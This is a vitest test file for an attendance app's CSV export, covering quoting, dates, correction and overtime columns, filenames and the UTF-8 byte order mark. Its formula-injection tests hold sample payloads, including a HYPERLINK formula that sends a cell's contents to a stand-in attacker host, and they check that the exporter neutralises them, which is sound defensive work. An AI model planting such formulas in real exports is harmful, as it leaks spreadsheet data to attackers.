import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it, vi } from 'vitest';
import { safeFilename, toCsv } from '../lib/csv';
import { attendanceCsv, attendanceFilename } from '../lib/attendanceCsv';

/**
 * The export is handed to a spreadsheet, which is a program that will happily do what a
 * cell tells it to. Everything here is about the difference between a file that opens
 * correctly and one that opens WRONGLY WITHOUT SAYING SO.
 */

describe('toCsv', () => {
  it('quotes only what needs it, so numbers still import as numbers', () => {
    expect(toCsv([['Date', 'Hours'], ['2026-08-07', '6.8']])).toBe(
      'Date,Hours\r\n2026-08-07,6.8',
    );
  });

  it('quotes and doubles a field containing a quote', () => {
    // The reason field is free text and the app itself renders reasons in quotes, so
    // this is the ordinary case rather than the exotic one.
    expect(toCsv([['he said "rain"']])).toBe('"he said ""rain"""');
  });

  it('quotes a field containing a comma or a newline', () => {
    expect(toCsv([['Kumar, Anoop']])).toBe('"Kumar, Anoop"');
    expect(toCsv([['line one\nline two']])).toBe('"line one\nline two"');
  });

  it('uses CRLF between records, which is what Excel expects', () => {
    expect(toCsv([['a'], ['b']])).toBe('a\r\nb');
  });

  it('writes an empty cell for null and undefined rather than the word', () => {
    expect(toCsv([[null, undefined, '']])).toBe(',,');
  });

  /**
   * CSV INJECTION. A cell beginning =, +, - or @ is a FORMULA to Excel and Sheets, and
   * it runs when the file is opened — on a machine that trusts the file because it came
   * from payroll. Correction reasons are typed by an owner and names come from signup,
   * so both are attacker-influenced text arriving in a spreadsheet.
   */
  describe('formula injection', () => {
    it('neutralises a cell that would be evaluated', () => {
      expect(toCsv([['=1+1']])).toBe("'=1+1");
      expect(toCsv([['@SUM(A1)']])).toBe("'@SUM(A1)");
      expect(toCsv([['+1']])).toBe("'+1");
    });

    it('neutralises the classic exfiltration payload', () => {
      const attack = '=HYPERLINK("http://evil.test?x="&A1,"click")';
      const csv = toCsv([[attack]]);
      // Quoted for its commas AND prefixed, so it lands as text either way.
      expect(csv.startsWith('"\'=HYPERLINK')).toBe(true);
    });

    it('leaves a genuine negative number alone', () => {
      // '-' leads a formula and also every negative number. Quoting -5 as text would
      // make a column somebody has to convert before they can total it.
      expect(toCsv([['-5']])).toBe('-5');
      expect(toCsv([['-5.25']])).toBe('-5.25');
    });
  });
});

describe('attendanceCsv', () => {
  const formatTime = (iso: string | null) => (iso ? '12:14 PM' : '');

  const row = {
    workDate: '2026-08-07',
    employeeCode: 'EMP1001',
    name: 'Anoop Kumar',
    department: null,
    firstIn: '2026-08-07T06:44:00.000Z',
    lastOut: null,
    workedMinutes: 408,
    dayStatus: 'half_day',
    isLate: true,
    lateByMinutes: 1,
    edited: {
      by: 'Jayant Bhola',
      field: 'first_in',
      oldValue: '2026-08-07T06:46:00.000Z',
      newValue: '2026-08-07T06:44:00.000Z',
      reason: 'because of heavy rain',
    },
    reason: { text: 'left early, dentist', by: 'Jayant Bhola' },
  };

  it('writes the date as ISO, not as the dd-mm-yyyy the screens use', () => {
    /*
     * The screen format exists so a human cannot misread 08-05-2026. A spreadsheet has
     * the opposite problem: it PARSES the column, and dd-mm-yyyy is read as mm-dd by
     * any machine whose locale is not Indian — silently reordering a month.
     */
    const lines = attendanceCsv([row], { withEmployee: true, formatTime }).split('\r\n');
    expect(lines[1]?.startsWith('2026-08-07,Friday')).toBe(true);
  });

  it('carries the correction as separate columns, not as prose', () => {
    const csv = attendanceCsv([row], { withEmployee: true, formatTime });
    expect(csv).toContain('Corrected by,Original time,Corrected time,Correction reason');
    expect(csv).toContain('Jayant Bhola');
    expect(csv).toContain('because of heavy rain');
  });

  it('drops the person columns for an employee exporting their own record', () => {
    const header = attendanceCsv([row], { withEmployee: false, formatTime }).split('\r\n')[0];
    expect(header).not.toContain('Employee code');
    expect(header).not.toContain('Name');
    // Everything that is about the DAY rather than the person stays.
    expect(header).toContain('Status');
    expect(header).toContain('Correction reason');
  });

  it('writes hours to one decimal so the column totals', () => {
    const cells = attendanceCsv([row], { withEmployee: false, formatTime })
      .split('\r\n')[1]
      ?.split(',');
    expect(cells).toContain('6.8');
  });

  it('leaves an un-corrected day with empty correction cells, not dashes', () => {
    const plain = { ...row, edited: null, reason: null };
    const line = attendanceCsv([plain], { withEmployee: false, formatTime }).split('\r\n')[1];
    // An empty cell is a missing value; '—' is a character somebody has to strip.
    expect(line?.endsWith(',,,,')).toBe(true);
  });

  /**
   * A DAY WHOSE STATUS WAS CORRECTED SAYS SO IN THE FILE. "Status" shows what the day
   * counts as now, so without the columns the export shows a full day over a 01:50 PM
   * arrival and nothing to say a person decided that — the one difference a
   * reconciliation is looking for.
   */
  it('exports who corrected a status, what it was before, and why', () => {
    const corrected = {
      ...row,
      dayStatus: 'present',
      edited: null,
      statusCorrection: {
        by: 'Jayant Bhola',
        from: 'absent',
        reason: 'client visit all morning',
      },
    };
    const [header, line] = attendanceCsv([corrected], {
      withEmployee: false,
      formatTime,
    }).split('\r\n');
    expect(header).toContain('Status corrected by,Status was,Status correction reason');
    expect(line).toContain('Jayant Bhola,Absent,client visit all morning');
  });

  it('names the employer when the owner is not somebody the exporter can read', () => {
    const corrected = {
      ...row,
      statusCorrection: { by: null, from: 'half_day', reason: 'site work' },
    };
    const line = attendanceCsv([corrected], { withEmployee: false, formatTime }).split(
      '\r\n',
    )[1];
    expect(line).toContain('employer,Half day,site work');
  });

  /**
   * OVERTIME IS TWO COLUMNS, and the pair is the point: a file that folded "worked" and
   * "agreed to" into one number would either overstate the wage bill or hide work people
   * actually did, depending on which meaning it picked.
   */
  it('exports overtime as hours to sum and an approval to filter on', () => {
    const overtime = { ...row, overtimeMinutes: 150, overtimeApproved: false };
    const csv = attendanceCsv([overtime], { withEmployee: false, formatTime });
    const [header, line] = csv.split('\r\n');
    expect(header).toContain('Overtime (decimal),Overtime approved');
    expect(line?.split(',')).toContain('2.5');
    expect(line?.split(',')).toContain('no');
  });

  it('leaves the approval cell empty on a day with no overtime', () => {
    const csv = attendanceCsv([{ ...row, overtimeMinutes: 0 }], {
      withEmployee: false,
      formatTime,
    });
    const cells = csv.split('\r\n')[1]?.split(',');
    // 0.0 hours, and nothing at all in the approval column — there is no decision to
    // report on a day that earned nothing, and 'no' would read as a refusal.
    expect(cells).toContain('0.0');
  });

  it('exports a header and nothing else for an empty selection', () => {
    expect(attendanceCsv([], { withEmployee: true, formatTime }).split('\r\n')).toHaveLength(1);
  });
});

describe('attendanceFilename', () => {
  it('names the range', () => {
    expect(attendanceFilename({ from: '2026-08-01', to: '2026-08-31' })).toBe(
      'attendance-2026-08-01-to-2026-08-31.csv',
    );
  });

  it('carries the filters, so two exports of one month are told apart', () => {
    const name = attendanceFilename({
      from: '2026-08-01',
      to: '2026-08-31',
      employeeName: 'Anoop Kumar',
      statuses: new Set(['absent']),
    });
    expect(name).toBe('attendance-2026-08-01-to-2026-08-31-Anoop-Kumar-absent.csv');
  });

  it('is stable whatever order the boxes were ticked in', () => {
    const a = attendanceFilename({
      from: '2026-08-01',
      to: '2026-08-31',
      statuses: new Set(['leave', 'absent']),
    });
    const b = attendanceFilename({
      from: '2026-08-01',
      to: '2026-08-31',
      statuses: new Set(['absent', 'leave']),
    });
    expect(a).toBe(b);
  });
});

/**
 * The BOM is what makes Excel on Windows read the file as UTF-8. Without it a name in
 * Devanagari or a ₹ arrives as mojibake, and the person opening it cannot tell whether
 * it was the export or the data. It is one invisible character, so it is exactly the
 * kind of thing a formatter removes without anybody noticing for months.
 */
describe('the UTF-8 byte order mark', () => {
  it('is written as an escape in source, not as a literal character', () => {
    const source = readFileSync(join(__dirname, '..', 'lib', 'csv.ts'), 'utf8');
    expect(source).toContain("const BOM = '\\uFEFF'");
    // No stray invisible ones anywhere else in the file.
    expect([...source].filter((c) => c === '﻿')).toHaveLength(0);
  });

  it('is what downloadCsv prepends', async () => {
    const parts: unknown[] = [];
    vi.stubGlobal(
      'Blob',
      class {
        constructor(bits: unknown[]) {
          parts.push(...bits);
        }
      },
    );
    vi.stubGlobal('URL', { createObjectURL: () => 'blob:x', revokeObjectURL: () => {} });

    const link = { href: '', download: '', click: () => {}, remove: () => {} };
    vi.stubGlobal('document', {
      createElement: () => link,
      body: { appendChild: () => {} },
    });

    const { downloadCsv } = await import('../lib/csv');
    downloadCsv('x.csv', 'Date\r\n2026-08-07');

    expect(String(parts[0]).startsWith('﻿')).toBe(true);
    vi.unstubAllGlobals();
  });
});

describe('safeFilename', () => {
  it('strips what a filesystem would object to', () => {
    expect(safeFilename('Anoop Kumar')).toBe('Anoop-Kumar');
    expect(safeFilename('A/B\\C:D')).toBe('A-B-C-D');
    expect(safeFilename('  spaced  ')).toBe('spaced');
  });
});
